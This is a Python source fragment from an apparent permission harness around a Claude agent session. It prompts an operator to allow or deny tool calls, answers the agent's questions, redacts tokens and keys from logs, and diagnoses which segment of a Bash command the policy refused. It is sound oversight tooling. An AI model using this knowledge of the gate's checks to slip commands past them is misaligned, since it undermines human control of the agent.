    detail = _summarize_input(tool_name, tool_input)
    log_escalate(tool_name, detail)
    answer = await _ainput("  Allow? (y/n): ")
    if answer.strip().lower().startswith("y"):
        log_tool(tool_name, detail, "ALLOW")
        return PermissionResultAllow(updated_input=tool_input)
    log_denied(tool_name, detail)
    return PermissionResultDeny(message="Denied by user", interrupt=False)


async def _interactive_question(tool_input: dict[str, Any]) -> PermissionResult:
    """Prompt the operator on stderr for an ``AskUserQuestion`` tool call.

    For each question in ``tool_input["questions"]``: renders the question,
    lists numbered options (when ``q["options"]`` is a list), then reads one
    line. Integer input in ``[1, len(options)]`` selects the labeled option
    verbatim; anything else — non-integer, out-of-range, empty — is taken as
    a free-text answer. Questions without ``options`` are always free-text.
    ``AskUserQuestion`` never denies through this path; the only Deny return
    is the malformed-input guard below.

    Answers are keyed by question text and returned as
    ``PermissionResultAllow(updated_input={"questions": ..., "answers": ...})``,
    matching the SDK's expected shape for :class:`AskUserQuestion`.
    """
    questions = tool_input.get("questions")
    if not isinstance(questions, list):
        return PermissionResultDeny(
            message="Malformed AskUserQuestion: missing questions array",
            interrupt=False,
        )

    answers: dict[str, str] = {}
    for q in questions:
        if not isinstance(q, dict):
            continue
        question = str(q.get("question", ""))
        options = q.get("options") if isinstance(q.get("options"), list) else None
        log_question_escalate(question)
        if options:
            for i, opt in enumerate(options, start=1):
                label = opt.get("label", "") if isinstance(opt, dict) else str(opt)
                sys.stderr.write(f"  {i}. {label}\n")
            raw = (await _ainput("\n  Your answer: ")).strip()
            try:
                idx = int(raw)
                if 1 <= idx <= len(options):
                    opt = options[idx - 1]
                    answers[question] = opt.get("label", "") if isinstance(opt, dict) else str(opt)
                    continue
            except ValueError:
                pass
            answers[question] = raw
        else:
            answers[question] = (await _ainput("\n  Your answer: ")).strip()

    first_q = questions[0].get("question", "") if isinstance(questions[0], dict) else ""
    first_a = next(iter(answers.values()), "")
    log_question(first_q, first_a)
    return PermissionResultAllow(
        updated_input={"questions": questions, "answers": answers}
    )


async def _ainput(prompt: str) -> str:
    """Async-safe blocking stdin readline paired with a stderr prompt.

    Bridges synchronous ``sys.stdin.readline`` into the asyncio event loop by
    dispatching the blocking call to the default thread executor. The event
    loop stays responsive (guardrail watchdogs, background emitters keep
    firing), but the SDK's ``can_use_tool`` callback that awaited this
    function is held until the operator hits enter — so the Claude session
    itself is blocked at the tool boundary, same shape as a slow relay.

    ``prompt`` is written directly to ``sys.stderr`` and NOT routed through
    :func:`claude_pilot.logger.write_log`, so under ``--log-dir`` the prompt
    text does not reach the file sink. Escalation logs above the prompt
    still do. See ``docs/permissions-interactive-fallback.md``.

    No timeout. A stuck ``readline`` returns only on newline, EOF, or a
    signal that unwinds the executor (SIGINT via the CLI's signal handler).
    """
    import asyncio

    sys.stderr.write(prompt)
    sys.stderr.flush()
    loop = asyncio.get_running_loop()
    return await loop.run_in_executor(None, sys.stdin.readline)


# ── Input summarizers (shared with relay payloads) ──────────────────────────

_BEARER_RE = re.compile(r"(Bearer\s+)\S+", re.IGNORECASE)
_SK_ANT_RE = re.compile(r"(sk-ant-\S{0,6})\S*")
_GHP_RE = re.compile(r"(ghp_\S{0,4})\S*")
_XOXB_RE = re.compile(r"(xoxb-\S{0,4})\S*")
_KV_SECRET_RE = re.compile(r"(TOKEN|KEY|SECRET|PASSWORD|CREDENTIAL|API_KEY)=\S+", re.IGNORECASE)


def _scrub_secrets(text: str) -> str:
    text = _BEARER_RE.sub(r"\1[REDACTED]", text)
    text = _SK_ANT_RE.sub(r"\1...[REDACTED]", text)
    text = _GHP_RE.sub(r"\1...[REDACTED]", text)
    text = _XOXB_RE.sub(r"\1...[REDACTED]", text)
    text = _KV_SECRET_RE.sub(r"\1=[REDACTED]", text)
    return text


def _summarize_input(tool_name: str, tool_input: dict[str, Any]) -> str:
    if tool_name == "Bash":
        return _scrub_secrets(str(tool_input.get("command", ""))[:200])
    if tool_name in ("Write", "Edit", "Read"):
        return str(tool_input.get("file_path", ""))
    if tool_name in ("Glob", "Grep"):
        return str(tool_input.get("pattern", ""))
    if tool_name == "Skill":
        skill = str(tool_input.get("skill", "unknown"))
        args = tool_input.get("args")
        suffix = f" {_scrub_secrets(str(args)[:100])}" if args else ""
        return f"{skill}{suffix}"
    return _scrub_secrets(json.dumps(tool_input, default=str)[:150])


# ── cpp#262: `[policy:deny]` observability (OBSERVABILITY ONLY, NO decision) ───
#
# For a multi-line script the old `[policy:deny]` line showed only the START of
# the command and never named WHICH compound segment was refused. Raw newlines
# in `detail` meant a `grep '[policy:deny]'` returned only line 1, and the
# `rule_id` + `(terminal)/(non-terminal)` suffix landed on a LATER physical line
# or were lost to the 200-char truncation. 57ad9d76's "15 `cd <WT> && …`
# refusals" were multi-line scripts whose faulty line was elsewhere (`make`,
# `cargo run`, `env`, `sed -i`); the misleading log nearly signed an admission
# extension (cpp#256). The helpers below name the first offending segment and
# its cause, and carry a hash of the full command, so the line is self-contained
# and recoverable. EVERYTHING here is a read: it is consumed ONLY by the log
# string and never feeds back into any gate, so admission and lethality stay
# byte-identical (AC5). The decision of WHICH segment broke the chain is taken
# by `_bash_allow_is_chain_safe` / the per-segment tier3 / `_destination_veto_
# reason` exactly as before; this re-walk only REPORTS it.


class _RefusedSegment(NamedTuple):
    """The first refused compound segment of a Bash command + why (cpp#262).

    ``offender_count`` is how many segments are offenders (``>= 1``); the log
    names the first and, when it is ``> 1``, how many in total. Purely
    diagnostic. (Not named ``count`` — that would shadow ``tuple.count``.)
    """

    segment: str
    cause: str
    offender_count: int


def _segment_refusal_cause(policy: Policy, segment: str, cwd: str) -> str | None:
    """Why this single compound segment would be refused, or ``None`` when it is
    not itself an offender (cpp#262 diagnostic — read-only).

    Priority mirrors the decision path's own order: the containment boundary
    first (`_destination_veto_reason`), then tier3 danger, then the policy
    verdict. A segment that is tier1-safe, or an independently clean (non-tier3)
    policy-allow, is NOT an offender — exactly the two "continue" cases of
    `_bash_allow_is_chain_safe`'s per-segment loop — and returns ``None``.
    """
    if not segment:
        return None
    dest = _destination_veto_reason(segment, cwd)
    if dest is not None:
        return f"dest-veto: {dest}"
    if is_tier3_dangerous(segment):
        return "tier3"
    # Mirror `_bash_allow_is_chain_safe`'s per-segment "safe" tests verbatim
    # (tier1-safe, or a clean non-tier3 policy allow) so a segment this helper
    # calls an offender is exactly one that path would have refused.
    if is_safe_bash_command(segment):
        return None
    pd = evaluate(policy, "Bash", {"command": segment})
    if (
        pd.decision == "allow"
        and not is_tier3_dangerous(segment)
        and not git_read_overreaches(segment)
    ):
        return None
    if pd.decision == "allow" and not is_tier3_dangerous(segment):
        return "chain-unsafe"
    if pd.decision == "allow":
        # allow but tier3 — already caught above; defensive.
        return "tier3"
    return "default-deny" if pd.rule_id is None else "chain-unsafe"


def _diagnose_refused_bash(
    policy: Policy, command: str, cwd: str
) -> _RefusedSegment | None:
    """Re-walk the compound segments of a refused Bash command and name the
    FIRST offender + its cause (cpp#262 AC2). Read-only: consulted ONLY by the
    log line, so it cannot change admission or lethality (AC5)."""
    if not isinstance(command, str) or not command:
        return None
    offenders: list[tuple[str, str]] = []
    for seg in _split_compound_command(command):
        cause = _segment_refusal_cause(policy, seg, cwd)
        if cause is not None:
            offenders.append((seg, cause))
    if not offenders:
        return None
    first_seg, first_cause = offenders[0]
    return _RefusedSegment(
        segment=first_seg, cause=first_cause, offender_count=len(offenders)
    )


def _command_hash(command: str) -> str:
    """Short sha256 prefix of the FULL (untruncated) command (cpp#262 AC4), so a
    truncated `[policy:deny]` line can be re-joined to the transcript
    (`~/.mika/data/pilot-transcripts/<id>.jsonl`) without timestamp heuristics.
    """
    return hashlib.sha256(command.encode("utf-8", "surrogatepass")).hexdigest()[:12]


def _bash_deny_display_detail(
    base_detail: str, command: str, diag: _RefusedSegment | None
) -> str:
    """The command excerpt shown on the deny line. Normally the same 200-char
    window as every other log (`base_detail`); but when the faulty segment falls
    OUTSIDE that window, show the segment preferentially (cpp#262 AC3) so
    truncation never drops what was actually refused."""
    if diag is None:
        return base_detail
    seg_scrubbed = _scrub_secrets(diag.segment)
    if seg_scrubbed and seg_scrubbed not in base_detail:
        return seg_scrubbed[:200]
    return base_detail


def _bash_deny_log_fields(
    policy: Policy,
    tool_name: str,
    tool_input: dict[str, Any],
    cwd: str,
    detail: str,
) -> tuple[str, dict[str, Any]]:
    """`(display_detail, kwargs)` for `log_policy_deny` / `_with_notify` on a
    Bash refusal (cpp#262): a possibly segment-preferring excerpt plus the
    diagnostic + command hash. For non-Bash, or on any diagnostic failure,
    returns `(detail, {})` — the diagnostic can NEVER crash or alter the deny
    path (observability must not touch the decision, AC5)."""
    if tool_name != "Bash":
        return detail, {}
    command = tool_input.get("command")
    if not isinstance(command, str) or not command:
        return detail, {}
    try:
        diag = _diagnose_refused_bash(policy, command, cwd)
        display = _bash_deny_display_detail(detail, command, diag)
        fields: dict[str, Any] = {"cmd_hash": _command_hash(command)}
        if diag is not None:
            fields["segment"] = diag.segment
            fields["cause"] = diag.cause
            fields["segment_count"] = diag.offender_count
        return display, fields
    except Exception:  # pragma: no cover — diagnostic must never affect the deny
        return detail, {}
